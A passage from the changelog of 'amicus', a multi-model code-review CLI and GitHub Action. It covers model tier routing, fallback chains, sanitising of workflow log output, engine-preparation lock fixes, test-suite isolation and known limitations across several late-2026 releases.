  Neon both cost more (prices in the `gemini` entry above). `economy` picks Gemini 3.5 Flash-Lite, as
  4.21.0 did. But on a catalog that lists `google/gemini-3.8-flash-tts` and
  `google/gemini-3.8-flash-lite-tts` (the live catalog had both on 2026-12-11), 4.21.0 picked those
  text-to-speech models for `balanced` and `economy`. No Google tier can pick a text-to-speech,
  image, live, `-customtools` or `:batch` variant any more, even one with the highest version
  number. You see it when you save a Google key (`amicus key google`, `amicus setup`): the model
  picker preselects the pick of your `routing.tier` (`balanced` unless you set it). A provider
  default you already saved is not changed by upgrading, but saving a Google key again, when amicus
  can read a model catalog (live or cached; with none, no default is set), replaces it: with your
  choice at the picker's prompt, or with the tier's pick when there is no prompt (`amicus key` with
  `--json` or `--quiet`, or with no terminal). So if you saved a Google key with 4.21.0, the
  provider default it saved may be one of those text-to-speech models: save the key again
  (`amicus key google <key>`, or `amicus setup`) to replace it.
- **Upgrade note: the opt-in fallback moves only to a cheaper tier when the failed model's id names
  a tier, and an id that names no single tier gets no derived chain** (B-RC-8), for every vendor.
  With `--fallback` (or `fallbacks.enabled`), a failed leg whose model's id names exactly one tier
  (a current pick or an older Claude or Gemini id, for example)
  now falls back only to the current picks of the tiers below that one; a cheaper tier with no model
  of its own in the catalog adds none. Before, a stale id was offered the vendor's whole ladder minus
  itself, dearest first, and a current pick the ladder below its position, which in a sparse catalog
  could hold a dearer borrowed model. A pinned Gemini 3.1 Pro Preview leg now falls back to Gemini 4 Hydrogen, then 3.5
  Flash-Lite, never to Neon. An id that names no single tier now gets no derived chain, where 4.21.0
  offered the vendor's whole ladder, dearest first. Such ids include a Google variant
  (`-customtools`, `:batch`, `-tts`), a bare deepseek id (it names two tiers), and a gateway-only
  vendor's non-flagship model, such as a MiniMax M3 pin or the budget council's `qwen-coder`. A
  rate-limited leg on such a model now fails as it would without `--fallback`, unless you set a chain
  in `fallbacks.chains`, and the run says so once per leg (a `Notice:` line on a fan-out, a `Note:`
  on a council run), with the key to set. The key is the model's full routed id, or its vendor:
  for `qwen-coder`, `openrouter/qwen/qwen3-coder-next`, or `qwen`. A vendor key applies to every
  model of that vendor that has no key of its own, the flagship included. An alias such as
  `qwen-coder` is not a key: a chain set under it is never read. A chain you set is used as it is.
- **The intent refusal now says what it got** (B-OTH-5). A `null` intent reads `got null`, and any
  other value that is not a string reads `got a value of type <typeof>`. It used to read "got a
  object value", and `null` was called an object.
- **The `--no-tree=false` refusal now names the briefing-only option** (B-OTH-6). It reads
  "--no-tree does not take a false value (--no-tree=false): write --tree to require the copy,
  --no-tree alone to stay briefing-only, or drop --no-tree for the default". Both older options make
  the copy; `--no-tree` alone keeps the 4.19.0 behaviour. docs/council.md has the same sentence.
- **The council workflow's briefing-only warning and its printed CLI output no longer pass control or
  format characters** (B-CI-33). The one-line cause on a `::warning::` line is now one node call. It
  drops CR, LF, backtick and `%`, and turns the
  other C0 and C1 controls and the Unicode format characters (a right-to-left override, zero-width
  characters) into `?`, as the coverage step already did. A failed council run's own output (`council-cli.json`),
  which the step prints to the log, has the same characters turned into `?` (its newlines and tabs are kept), and no
  line of it can carry a workflow command: `::` at a line's start and `##[` anywhere are broken. A refusal that quotes
  a hostile file name no longer reaches the runner log in raw form through either of them, nor through the CLI's own
  stderr, which this release cleans too (below). The check run's annotations, which quote a Confirmed finding's
  claim, are not cleaned this way.
- **One neutral wording when the council runs without its copy** (B-CI-34). The coverage line reads
  "coverage: briefing only: the council could not run with its copy", also after a briefing-only
  rerun, and the unpack step's warning reads "the council could not run with its copy: <cause>. This
  run is briefing only." The warning said "the council's copy could not be made", and the coverage
  line said "the copy could not be made", even after a rerun, when the copy was made and the run was
  refused for another reason. A rerun's own warning is unchanged.
- **Upgrade note: a council run that ends with no verdict now fails the Council Review check,
  unless `fail_on: none`** (B-CI-36 (b)). A run that ends with `overallVerdict: null` (the chair
  failed or gave no parseable `VERDICT` line, or the cost ceiling was reached after the tally but
  before the chair ran) used to set the check to `neutral`, which GitHub counts as passing a required
  check, so a run that reviewed nothing could satisfy it. Under `fail_on: rethink` (the default) and
  `fix` it now sets `failure`; under `fail_on: none` it stays `success`, and the `council` job's own
  result is unchanged. A provider outage that leaves no verdict therefore blocks a merge that
  requires the check until the review runs again. A run that does not finish (fewer than two seats
  reviewed, the usual result of a full provider outage, or the cost ceiling reached before
  cross-review) fails the job at its run step under every `fail_on`, `none` included, as before, and
  posts neither the check nor the comment. A caller gets this when it runs this version of the
  workflow. The table is in docs/council.md, "What the Council Review check reports".
- **A council run that ends with no verdict says why** (B-CI-36 (a)). The sticky comment used to
  say "the chair produced no parseable VERDICT line" for every null verdict, and the check run said
  `VERDICT: null`. Both now quote the cause the run recorded (the reason on the first `chair-failed`
  or `chair-skipped-cost-ceiling` record in `verdict.json`): the comment and the check summary read
  `**Chair verdict:** none — <cause>`, and the check title `VERDICT: none — <cause> — Confirmed …`.
  The cause is redacted and rendered inert as a lost seat's cause is, cut to 300 characters (100 for
  the title), and any comment marker or footer phrase in it is marked as model text. A run that
  recorded none says `no cause was recorded`.
- **The comment lists seats whose findings were lost** (B-CI-36 (c)). The lost-seat section, now
  headed "Lost seats and lost findings (cause as recorded)", also lists each seat that reviewed but
  whose findings did not reach the tally: `- seat <seat>: reviewed, but its findings did not reach
  the tally: <cause>`. A run whose findings were lost no longer reads as clean. Such a seat still
  counts as reviewed: `seatsReviewed` is unchanged.
- **The OpenRouter credit preflight says that runs started together share the money** (B-CI-36
  (d)). Each run's preflight counts the key's whole remaining money as its own, so runs started at
  the same time can each pass it and then run the key dry together, as this release's three review
  rounds did on 2026-12-13. Every preflight message that quotes the remaining money now adds
  `(runs started at the same time share this money)`, and docs/council.md says to start council runs
  one at a time when the key is low. The preflight is code in the package and the workflow installs
  the released amicus, so the Action shows the clause only once this release is published.
- **The CLI's own stderr reaches the Council Review Action's log cleaned.** Both `amicus council run`
  launches send their stderr through one cleaner, line by line as it is written: CR is dropped, the
  other control, format and line-separator characters become `?` (tabs stay), and a `::` at a line's
  start becomes `: :` and `##[` anywhere `# #[`, so no line can carry a workflow command. A line it
  cannot clean becomes `(a line of the council's stderr could not be cleaned)`, and the cleaner reads
  on to the end of the stream; the step's exit code is still amicus's. When a failed run prints the
  CLI's JSON output (`council-cli.json`), it goes through the same cleaner, so the two follow one set
  of rules.
- **PRIVACY.md says what the Council Review GitHub Action keeps on GitHub.** The workflow runs on a
  GitHub-hosted runner and leaves a check run, a pull-request comment and a `council-run` evidence
  artifact (on a cancelled run, a `spend-ledger` artifact) in the repository that runs it; anyone
  who can read the repository can download the artifacts for the retention period. The copy of the
  pull request's files is not uploaded. The policy's effective date became December 13, 2026, and the
  site's privacy page now has PRIVACY.md's "Engine preparation" section too.

### Fixed

- **A throw inside the council's pre-launch gate no longer leaves its engine server running** (#322).
  `seatToolsGate` starts a server to check the seats' tools. If anything after that threw, such as the
  notice callback, the server kept running. The gate now releases it once and rethrows the original
  error unchanged.
- **An internal error in the council's seat-tools check now ends the run as an error.** When the
  check before launch threw (only a bug makes it throw), `amicus council run` printed
  `Fatal error: <message>` and exited 1, and run.json kept the status `running` for a run that had
  ended. The run now ends through its normal result path: run.json has the status `error`, with the
  code `INTERNAL` and the message, the CLI prints `Council run <id>: error (exit 1)` and
  `error: INTERNAL: <message>` (with `--json`, the error document), and the exit code is still 1.
  4.21.0 and earlier releases had the same defect.
- **A council run stopped during its first engine start no longer starts the engine again.** A
  review that makes its copy by default starts the engine once more without the copy when its first
  attempt is refused, and one whose judges read the copy by default starts it once more without the
  judges' read access when the judge agent is refused. A Ctrl+C or an MCP abort during the first
  start did not stop that: the run still started the engine a second time and printed the notice
  that the copy or the judges' read access was skipped. The run now ends with exit 130 (Ctrl+C) or
  143 (an abort) and run.json `aborted`, with no second engine start and no such notice.
- **An over-budget `amicus_start` is refused at once over MCP, whatever the route.** The MCP server
  checked the budget itself only for a headless start on its shared engine server. An interactive
  start and a start with `AMICUS_SHARED_SERVER=0` go to a child process instead, and so, since this
  release's engine preparation, does a headless start while the engine is not yet prepared. For
  those, `amicus_start` said the session had started, the child's budget gate refused the run, its
  error reached only the session's `debug.log`, and `amicus_status` then called the session
  `crashed` (`Process exited unexpectedly`). The server now checks the budget before it picks the
  route: `amicus_start` returns the `BUDGET_EXCEEDED` error with its hint, and starts no child.
- **The engine preparation added in this release was fixed before release** (B-ENG-9, B-ENG-10
  (a)–(d)). This release's own reviews found these five and more; no published release had engine
  preparation, so the later fixes are only in what Added (above) and docs/troubleshooting.md
  describe. Two of the five change what you can see in an engine folder: amicus now edits the
  folder's `package.json`, and it can leave a file named `.amicus-prepare-unfinished` there.
  Details: docs/troubleshooting.md, "Preparing the engine".
  - **A `.npmrc` save type no longer leaves the folder unprepared** (B-ENG-9). A `save-dev=true`,
    `save-peer=true` or `save-optional=true` line in a user or global `.npmrc` made npm save the
    plugin outside `dependencies`, so the folder still failed the readiness check after npm
    succeeded, and the preparation reported a failure. Before npm runs, amicus now writes
    `@opencode-ai/plugin` into the folder's `package.json` `dependencies` itself, at the engine's
    exact version, and removes it from `devDependencies`, `peerDependencies` and
    `optionalDependencies`; npm then runs with no package name, so no save type applies. A folder
    with no `package.json` gets one that declares only the plugin. Every other key and value is kept,
    in order, with the file's indent, line-ending style, leading BOM and trailing newline; amicus
    writes the file out again as JSON, so a non-empty array or object written on one line is spread
    over several, and mixed line endings all take the first one's style. A symbolic link stays a link
    (amicus writes its target), and a file that already declares the plugin that way is not
    rewritten. A `package.json` amicus cannot use (not valid JSON, not a JSON object, a
    `dependencies` field that is not an object, or a file it cannot read or write) starts no npm, is
    recorded like any failure, and says `Could not prepare the engine (<cause>). The engine cannot
    install its plugin there either until that is fixed; fix it, then run amicus doctor --fix.` npm
    now runs in the engine folder with `--no-workspaces` and without `--prefix`: with no package
    name, npm 10.9 on Windows installed the folder into itself under `--prefix .`. Without
    `--prefix`, npm reads its global config file (`<global prefix>/etc/npmrc`) under every launcher,
    where before it did so only under `npx`; the words amicus passes on npm's command line still win
    over it. Measured on npm 10.9.11 and 11.16.0 with each save type, `save=false`, a plugin already
    in `devDependencies`, and an engine folder that a parent folder lists as a workspace.
  - **A preparation that stopped half-way is no longer read as prepared** (B-ENG-10 (a)). Just
    before npm starts in a folder, amicus writes `.amicus-prepare-unfinished` into it, with its
    process id and the time: npm started here and has not been seen to finish. A folder amicus cannot
    mark starts no npm (`the folder <folder> could not be marked as being prepared (<error code>)`).
    Amicus removes the file once npm exits 0 and the folder is prepared, the plugin's own files
    included; a stopped, timed-out, failed or killed npm leaves it. Such an npm can leave an older
    `package-lock.json` beside a partial `node_modules`, which the engine's own check counts as
    prepared; amicus did too, and cleared the failure record. Now a folder that holds the file is not
    prepared (the one exception closes this entry), by one rule used for a preparation, an engine
    start under MCP, the `amicus doctor` row and the MCP failed line: the next preparation runs npm
    there, unless the 24-hour back-off names that folder (`amicus doctor --fix` does at once), and
    the doctor row can read `not prepared: <folder> (an earlier preparation stopped before it
    finished)`. When the
    folder already passes the engine's own check, the engine will not install its plugin there
    itself, so the failure line and the 24-hour skip line say `<folder> is not finished, and the
    engine will not install its plugin there itself; run amicus doctor --fix to try again.` A later
    complete install in the folder whose `package-lock.json` is strictly newer than the file (the
    engine's own, for example) makes the folder count as prepared; the file then stays until
    amicus's next successful npm there.
  - **A reused process id no longer holds the preparation lock** (B-ENG-10 (b)). The lock now
    records a beat and a random nonce, and its holder rewrites it every 30 s; a lock more than 2
    minutes past its last rewrite is stale whatever its process id. A dead holder's lock whose
    process id another process had taken counted as live, so a waiting amicus waited out the whole
    300 s and then failed; it now takes the lock over within about 2 minutes. A new holder reads its
    lock back and stands down if another process took the lock in the same instant, and a holder
    rewrites or removes the lock only after checking that it still holds its own nonce (Known limits,
    below, names the instant a removal can still miss). The engine self-heal's lock, which has no
    beat, is judged as before, except that an empty or corrupt lock younger than 10 seconds now
    counts as one being created.
  - **A lock released while it was being read no longer counts as live** (B-ENG-10 (c)). The check
    reads the lock once, and a lock gone when read has no live holder; it could count as live for one
    more poll.
  - **The MCP failed line uses the same readiness rule** (B-ENG-10 (d)). After a failed
    preparation, the MCP server's failure line (in `amicus_status`) stays while another amicus is
    still installing into a folder and while a folder is unfinished by the rule above. It used to go
    as soon as the folder looked prepared, a few seconds early while another amicus installed.

### Internal

- **The test suite no longer writes into the repository it runs from, and the unit suite no longer
  collides with a second run.** The pre-push hook in a linked worktree runs the suite with git's
  `GIT_DIR` pointing at the shared repository, and suites that ran git inherited it: on 2026-12-11
  that set `core.bare = true` (no checkout worked until it was reset), added an `include.path` and
  created a tag. A jest global setup now deletes every `GIT_` variable before any worker starts. It
  also gives each run its own hermetic config folder (B-CI-19), which the unit suite uses, so two
  unit suites in two checkouts at once no longer empty each other's folders. This holds for the unit
  suite only: the keyless integration runs (`npm run test:integration`) still share one sandbox home
  folder. A run folder the teardown cannot remove (a file still open on Windows) is named on stderr,
  not turned into a failed run. Details: docs/testing.md, "Run isolation".
- **The council's bounded file read holds only the bytes it read** (B-OTH-4). `readBounded` copies a
  short read into a buffer of exactly that size, so the rest of its 64 KiB chunk is not kept alive.
  The data and the size cap are unchanged.

### Known limits of this release

- **Gemini 4 Neon and MiniMax M4 have not yet sat on a council here.** `gemini-pro` and `minimax`
  follow them from this release; Gemini 4 Hydrogen has sat on this repository's own CI reviews as a
  seat.
- **The cause of a fallback is not in `verdict.json`.** As in 4.21.0, the workflow records it in
  `tree-fallback.json` beside `verdict.json` and in the coverage line.
- **The briefing-only rerun has still not run on a GitHub runner.** The eight council rounds on this
  repository since 4.21.0 all ran with the copy. Tests cover that path.
- **A preparation that stalls for more than about 90 seconds can lose its lock while its npm runs.**
  The lock goes stale 2 minutes after its holder last rewrote it, and that rewrite can come up to 30
  seconds before the stall, so the lock can go stale 90 to 120 seconds into a stall. A machine that
  sleeps, or a process that stops, mid-preparation can wake to find that another amicus
  has taken the lock over and runs its own npm in the same folder, beside the first one's. The first
  checks its nonce before it rewrites or removes the lock, but a removal can still take the new
  holder's lock in the instant between that check and the removal. And once the first one's npm
  succeeds, it removes the `.amicus-prepare-unfinished` file without asking whose it is, so if the
  new holder's npm then fails, nothing marks the folder unfinished.
- **A forward step of the wall clock can make a live holder's lock look stale**, so another amicus
  can take it over, with the two npms above. A step of just over 90 seconds is enough when it comes
  just before the holder's next 30-second rewrite.
- **Two amicus processes that find one stale lock in the same instant can both take it.** Each reads
  its new lock back and stands down if it is not its own, which settles every order but one: the
  first creates its lock and reads it back before the second removes the file it judged stale, by
  then the first one's lock. The window is the few microseconds between the second one's staleness
  read and its removal.
- **On Windows, a temp folder without NTFS's delete semantics (on a FAT drive or a network share,
  for example) can turn a takeover into a recorded failure.** When a holder that has stalled long
  enough to lose its lock (above) wakes and touches its lock in the same microseconds that a waiter
  takes it over, the waiter can get `the lock for <folder> could not be taken (EPERM)` instead of trying
  again, and the 24-hour back-off starts.
- **A backward step of the clock, or file times a restore tool sets, can make a half-done folder
  read as prepared, or a dead holder's lock read as live.** The `.amicus-prepare-unfinished` file is
  ignored once the folder's `package-lock.json` is newer than it. In a folder that holds an earlier
  complete install, a clock set back before amicus writes the file, or restored file times, can make
  that install's `package-lock.json` look newer, and the folder then reads as prepared while npm is
  unfinished. And a lock whose recorded time is ahead of a clock set back, whose holder is dead and
  whose process id another process has taken, reads as live until the clock passes that time by 2
  minutes.
- **With two or more engine folders, the failure line speaks for the first folder that failed.** A
  run tries every folder that needs it and that the 24-hour back-off does not name. A stop (amicus
  interrupted or shutting down, or npm ended by a stop signal such as Ctrl+C) ends the run: no
  folder after it is tried. Another folder can be unfinished and yet already pass the
  engine's own check, because it also failed in that run or because the 24-hour back-off skipped
  it, and the engine then skips its install there even when the line says the engine will install
  its plugin itself. So when two folders fail and the second already passes the engine's own check,
  the line's "the engine will install its plugin itself" is not true for that second folder. And
  inside the next 24 hours, the line that names that folder as not finished gives the first
  folder's cause, not its own: the record keeps only the first cause.
- **Inside the 24 hours after a recorded failure, an unfinished folder the record names stays
  unfinished**, and when it already passes the engine's own check the engine skips its own install
  there too. Amicus's own
  runs do not use that folder's packages; your own plugins and tools in the folder do. The skip line
  names the first such folder, `amicus doctor` warns that the engine is not prepared, and
  `amicus doctor --fix` retries at once.
- **An amicus hard-killed while it prepares the engine leaves its npm running** (kill -9, the
  out-of-memory killer, or a forced end on Windows). The lock it held then reads as stale at once,
  so another amicus can start a second npm in the same folder beside it.
- **A trusted project's `.opencode/` folder is not prepared.** The engine still installs its plugin
  there itself, on the first start that loads it, and that start waits on it, as before. See
  docs/troubleshooting.md, "Preparing the engine".
- **The three `cross-spawn` 7.0.6 advisories stated for 4.18.0 are still open** in the locked
  production tree (npm now rates one critical and two high): no dependency changed in this release,
  and the engine SDK still pins that version (BACKLOG B-ENG-7).

## [4.21.0] - 2026-12-11

A council release about what the Council Review GitHub Action can read. Its seats, judges and
debate legs now get a copy of the pull request's head, by default: the workflow writes the head
commit's files out from the git objects the job has already fetched, checks nothing out, runs
nothing from the pull request, and passes the copy to `amicus council run` with `--tree-from`. This
changes what leaves the runner: every file a seat, judge or debate leg opens goes to that leg's
model provider. A caller that passes `tree: false` keeps the briefing-only review. The workflow's
default cost ceiling rises from $2.00 to $4.00, because a council that reads costs more. No code
under `bin/`, `src/`, `schemas/`, `electron/`, `skills/` or `commands/` changed since 4.20.0: the
command line and the MCP server behave as they did, and this release changes the workflow and the
documentation that ships with the package. The upgrade notes under Changed cover the copy and the
ceiling.

### Changed

- **Upgrade note: the Council Review GitHub Action gives its seats and judges a copy of the pull
  request's head, by default (#307 step 5).** Before this change its council read the briefing
  only. Now the workflow writes the files of the head commit out with `git archive`, from the git
  objects the job has already fetched, into a folder under the runner's temp folder, and passes
  that folder to `amicus council run` with `--tree-from`. Nothing is checked out, nothing from the
  pull request is run, and no PR file is written to the run folder. Seats, judges and debate legs
  open files in the copy with `read`, `glob` and `grep`; the chair opens none. **More of the
  repository goes to the model providers:** the file names and file contents those tools return go
  to the provider each model runs on. The pull request's own `.gitattributes` cannot hide, rewrite
  or re-encode a file in the copy; links are removed, a submodule is an empty folder, and a Git LFS
  file is its pointer text; amicus then leaves out what it leaves out of every copy (see
  [docs/council.md](./docs/council.md#the-council-review-github-action-reads-a-copy-of-the-pr-head)).
  A caller that does not pass the new `tree` input gets the copy when it runs this version of the
  workflow; `tree: false` restores the briefing-only review. This repository's own pull requests
  always ask for the copy.
- **The Council Review workflow's default cost ceiling is $4.00, up from $2.00 (#307 step 5).**
  Seats and judges that read the copy take longer and cost more. A caller that passes `max_cost`
  keeps its own ceiling.

### Added

- **The `tree` input on the Council Review workflow** (`workflow_call`, default `true`). `false`
  gives the council the briefing alone.
- **A coverage line in the Council Review PR comment footer and check summary.** One line says what
  the council could read: a copy of the repository at the PR head (files, size, and whether the
  judges read it too), or the briefing only, with how much of the diff was shown.
- **When the copy cannot be made, the run says so.** An unpack folder that is not outside the run's
  folders, a head over the cap of 20,000 files or 200 MB, a head that cannot be read or unpacked, a
  pull request whose head changed after the run started (the copy would not be the commit the check
  is published on), an installed amicus with no `--tree-from`, or a first launch amicus refuses, for any reason, before
  starting anything (the run is then launched once more without the copy): the run goes ahead
  briefing only, with a warning on the workflow run naming the cause, the cause in the
  coverage line, and `tree-fallback.json` in the evidence artifact. The second launch passes
  `--no-tree` when the installed amicus has that flag, and no tree flag otherwise; this job's folder
  is not a git repository, so that launch makes no copy either way. It happens only when the
  workflow can confirm that nothing was dispatched or spent (both spend ledgers are absent or empty,
  and the run record, if there is one, shows no stage and no cost) and, when there is a run record,
  can move the first launch's records aside in the run folder. Otherwise there is no second launch, and the job fails with the first
  launch's refusal.
- **The evidence artifact keeps a refused first launch's output.** When that first launch is
  refused and the run is launched once more, the refusal's output (its JSON error document) is kept in
  `refused-first-launch/cli-stdout.json` instead of being overwritten by the second launch's. If it
  cannot be written there, a notice on the workflow run says so, and the second launch goes ahead.
- **The Council Review briefing lists every file the pull request changes,** with its status, up
  to 300 entries or 20,000 bytes, and says how many more were left out, so a reviewer knows which
  files exist when the diff was cut to fit.

### Known limits of this release

- **The cause of a fallback is not in `verdict.json`.** The released package has no field for it,
  so the workflow records it in `tree-fallback.json` beside `verdict.json` and in the coverage line.
- **The launch-once-more path has not yet run on a GitHub runner.** When amicus refuses the first
  launch with the copy before starting anything, the workflow launches once more without it, under
  the conditions in the entry above. Tests cover that path; no council run on a runner has taken it
  so far.
- **The three `cross-spawn` 7.0.6 advisories stated for 4.18.0 are still open** in the locked
  production tree: no dependency changed in this release, and the engine SDK still pins that version
  (BACKLOG B-ENG-7).

## [4.20.0] - 2026-12-10

A council release about what judges can read. On a review run that gives its seats a copy of the
repository, the Stage-2 judges and the debate legs can now open files in the same copy with `read`,
`glob` and `grep`, so a judge can open the code a finding depends on instead of taking the review's
word for it. This changes what leaves your machine: every file a judge or debate leg opens goes to
that leg's model provider. It is on by default whenever the run has a copy, from the command line
and over MCP; `--no-tree-judges` (over MCP, `treeJudges: false`) turns it off. The chair still has
no tools. Two flags now refuse what 4.19.0 accepted: `--agent` is no longer accepted on a review
run (task runs keep it), and `--no-tree` refuses a value it used to ignore: `--no-tree=false`, for
one, is now refused (write `--tree`, or drop the flag). Only a true word written with `=` is still accepted. With fallback on, a substitute is now held
to your `maxCostPerMtok` (`--no-cost-gate` lifts that cap), which can change what a run spends in
either direction, and is routed under the run's gateway setting. The upgrade notes under Changed
cover the judges, the two refused flags and the price cap.

### Changed

- **Upgrade note: judges and debate legs read the copy by default (#307).** Before this release the
  judges, the debate legs and the chair of every review run had no tools: they saw the reviews and
  the briefing material only. Now, on a review run that gives its seats a copy (the default inside a
  git repository, or a typed `--tree`, `--tree-ref` or `--tree-from`), each Stage-2 judge and each
  debate defence and re-vote leg works in that copy with `read`, `glob` and `grep` and no other
  tool, whatever the seats were given: a judge never has `webfetch` or `websearch`. **More of the
  repository leaves your machine:** the file names and contents those tools return go to the
  provider each judge or debate leg runs on. The judges are the models that reviewed as seats, and
  a judge may open files it did not open as a seat. With fallback on (`--fallback`, or
  `fallbacks.enabled`; off by default), a judge replaced after a rate-limit or overload failure may
  run on a provider no seat used, is routed under the run's `--gateway`, and can open the
  copy too. The chair, repair legs and debate repairs still have no tools. **Runs take longer and
  cost more:** measured on one repository on Windows on 2026-12-10, a reading judge leg cost about
  $0.15 and took about 5 minutes with about 30 tool calls, a debate defence or re-vote leg about
  $0.04 and 80 to 95 seconds, and two whole runs with debate cost $1.04 and $1.44 and took 20 to 25
  minutes. Pass `--no-tree-judges` (over MCP, `treeJudges: false`) to keep judges and debate legs on
  the reviews and the briefing material. A saved pack cannot carry this setting, so a run from a
  pack reads by default too.
  - **`--tree-judges` (over MCP, `treeJudges: true`) makes it a requirement.** It is refused before
    anything is launched or spent when the run has no copy: with `--no-tree`, on a task run, with a
    local `--tools` id, or when the default copy was skipped (the refusal names the reason).
  - **When the launch check cannot confirm the judge agent** and the run did not type either flag,
    the seats keep their copy, the judges run with no tools, and one Notice says so; a typed
    `--tree-judges` is refused instead.
  - **A run with no copy is unchanged**, as is a run with `--no-tree-judges`.
  - **More findings can land in Unchecked.** A reading judge votes `unverifiable` when it can check
    a claim neither from the material it was given nor in the copy, for example one that rests on
    third-party code or runtime behaviour; a claim the material already settles needs no file.
    Reading does not lift a raiser's `unchecked` mark: as in 4.19.0, two agreeing peers lift it only
    when the judges were given the whole material.
- **Upgrade note (breaking): `--agent` is refused on a review run (#307).** 4.19.0 printed a
  deprecation Notice for it. Now `amicus council run` with `--agent` and without `--intent task`
  stops before anything is launched or spent, with `Error: --agent is not available on a review
  run` (exit 1, `BAD_ARGS`) and a hint naming `--tools`, `--no-tree-judges` and task mode.
  `amicus_council_run` refuses `agent` on a review run the same way, naming `tools`,
  `treeJudges: false` and `intent: "task"`. The council engine itself refuses `agent` on a review
  run too (`BAD_ARGS`), after an unknown `intent` and before any engine server starts or any copy
  is touched, so a caller that reaches it without either door cannot run every leg on the engine's
  agent. Task runs (`--intent task`, `intent: "task"`) keep `--agent`. The launch check's refusal
  when the engine rendered the council agents differently, and the refusal when the engine cannot
  list its agents, no longer offer `--agent Plan` on a review run; on a task run they read as
  before. The refusal of a `--tools` id a seat may not be given (`bash`, for one) no longer offers
  `--agent Build` on a review run either, from the command line or over MCP: it points to a task
  run.
- **Upgrade note (breaking): `--no-tree` takes no value but an inline true word (#307).** In
  4.19.0 `--no-tree` ignored any value given with it: `--no-tree=false`, like any other
  `--no-tree=<value>`, ran briefing-only without a word, as the bare flag does. Now `--no-tree`
  takes no value, or a true word written with `=` (`true`, `1`, `yes`, `on`, `y`, in any case),
  which means what the bare flag means, and any other value written with `=` stops `council run`
  before anything is launched (exit 1, `BAD_ARGS`). A false word (`false`, `0`, `no`, `off`,
  `n`) gives `--no-tree does not take a false value (--no-tree=<word>): write
  --tree to require the copy, or drop --no-tree for the default`; any other inline value gives
  `--no-tree takes no value (or true): write --no-tree alone for a briefing-only run, or --tree to
  require the copy`; a true or false word written after a space (`--no-tree false`) gives `--no-tree
  does not take a separate value: ...`. Any other word after a space is not read as the flag's
  value: it is left as a stray word and the run goes ahead briefing-only, as the bare flag says.
  With a typed `--tree` on the same command line, any word left over is refused instead, with
  `--tree`'s own sentence.
  The new `--no-tree-judges` (Added) reads a value the same way, with its own sentences: a false
  word is refused with a pointer to `--tree-judges`, and `--tree-judges=false --no-tree-judges` is
  refused with `--tree-judges=false and --no-tree-judges both turn judge reading off; give one of
  them`.
- **Upgrade note: a fallback substitute is held to your price cap, and `--no-cost-gate` lifts it
  (#307).** The check that skips a substitute priced over the per-$/Mtok cap always used the
  built-in $60 per million tokens: your `maxCostPerMtok` was ignored, and `--no-cost-gate` did not
  lift it. It now uses the cap the run uses, on the command line, over MCP and in every council
  wave. **This changes what a run with fallback on can spend, in both directions.** With
  `--no-cost-gate`, or a `maxCostPerMtok` above 60, a substitute priced over $60 per million tokens
  that was always skipped before can now run and bill. With a positive `maxCostPerMtok` below 60, a
  substitute priced between your cap and $60 that used to run is now skipped, so a leg it used to
  rescue can stay failed when no cheaper chain entry is left; the skip is recorded (in
  `fallbackSkipped`, as `over-cap`, with the cap). Fallback is off by default (`--fallback`, or
  `fallbacks.enabled`).
- **The judges' part of the `Coverage:` line names their tools.** On a run whose judges read the
  copy it reads `judges: glob, grep, read` in place of `judges: no tools`, and `coverage.tools.judges`
  lists the three tools. A run whose copy was gone before judging records no judge tools.
- **The repository's own CI council seats deepseek v4.1 flash** (`openrouter/deepseek/deepseek-v4.1-flash-1017`, in place of `deepseek-v4-flash-0731`). Measured with the keyless probe on 2026-12-10 before the switch: in 6 reads (6 of them cold; opencode-ai 1.18.15, the bare `{}` descriptor CI registers, on Windows 11) this row never reached the wire below 65536 (the flag at 100000 arrived as `max_tokens` 100000 every time), so cold it does not bind the bound (the warm state was not observed); the bound stays 65536, measured on the chair, and outputBudget 64000 reached this row unclamped in 3 of 3 cold reads.

### Added

- **`--tree-judges` and `--no-tree-judges` on `council run`, and `treeJudges` on
  `amicus_council_run` (#307, step 4).** `run.json` records `treeJudges: true` on a run whose judges
  were given the copy, and `treeJudgesSkipped` with a `reason` when they were wanted and not given
  it, or lost it during the run; a run whose judges read and then lost the copy records both. The
  `tree` field of `amicus_status` and `amicus_wait` gains `judges: true`, `judgesSkipped` (the
  reason), or both, on a run that made a copy.
- **A copy lost during judging is announced on the `judge-tree-lost` channel.** If the copy is gone
  from its temporary folder when judging, a judge relaunch or a debate leg starts (a temporary-file
  cleaner, for example), the judge and debate legs from then on run with no tools, `run.json`
  records it, and one line says so: a `Note:` on a run that took the default (the exit code does not
  move), a `Notice:` and exit 2 on a run with a typed `--tree-judges`. If an earlier judge wave was
  launched with read tools, the record keeps them: `run.json` keeps `treeJudges: true` and
  `coverage.tools.judges` keeps the three tools, beside `treeJudgesSkipped`. The copy is checked
  again after the judge wave, a judge relaunch or a debate round that read has returned: found gone
  then, the same line says so, and that some legs in that wave may not have been able to open files.

### Fixed

- **The reusable council workflow's `models` and `allow_shipped_aliases` descriptions, and README, say that the default bench includes `gemini-hydrogen`**, which amicus does not ship, so a caller that keeps the default bench needs an alias map that binds it; `allow_shipped_aliases: true` alone still fails the pre-flight.
- **`schemas/council-run.schema.json` declares `error`** (an object with `code` and `message`, or null) and the other keys `run.json` carries (`pid`, `createdAt`, `completedAt`, `intent`, `seatTools`, `agentOverride`, a stage's `deadWaves`), and `schemas/council-run-live.schema.json` declares the `reason` and `tree` fields `amicus_status` returns. Both schemas stay open to fields they do not name.
- **`council run` help and its missing-briefing error name `--prompt-file`.** The help header showed `council run <briefing.md>`, a form the command never read, and a run with no briefing file was told `--prompt or --prompt-file is required`, naming an option `council run` refuses. The header now reads `council run --prompt-file <briefing.md> ...`, and the error is `Error: council run needs a briefing file: pass --prompt-file <briefing.md>`.
- **A leg that works in the copy, or a seat that works in the live project, is told so on its
  Project line (#307).** Seats, their retries, reading judges and debate legs on a run with a
  copy were told the run folder (for judges, its `_scratch` folder) as their project, a folder
  their tools may not open; in the measurement above, one judge aimed 51 calls there, all
  refused. They are now told `Project: the folder you are working in (a copy of the project under
  review)`. The copy's path is not put in any prompt or report. A seat that works in the live
  project (a run with a local `--tools` id and no copy) was told the run folder too, which its
  `read`, `glob` and `grep` tools may not open; it is now told `Project: the folder you are working
  in (the project itself, not a copy)`. Every other leg's Project line is unchanged.
- **`fanout --retry-failed` refuses a council wave (#307).** Its legs were relaunched with no
  council agent and no folder, so they ran on the engine's own Build agent in the run folder,
  outside the council agents' tool allowlist. It now stops before launching anything and points
  to `amicus council run`, which retries a failed Stage-1 seat once on its own during the run.
- **Fallback substitutes now honour `--gateway` (#307).** Before this release a substitute chosen
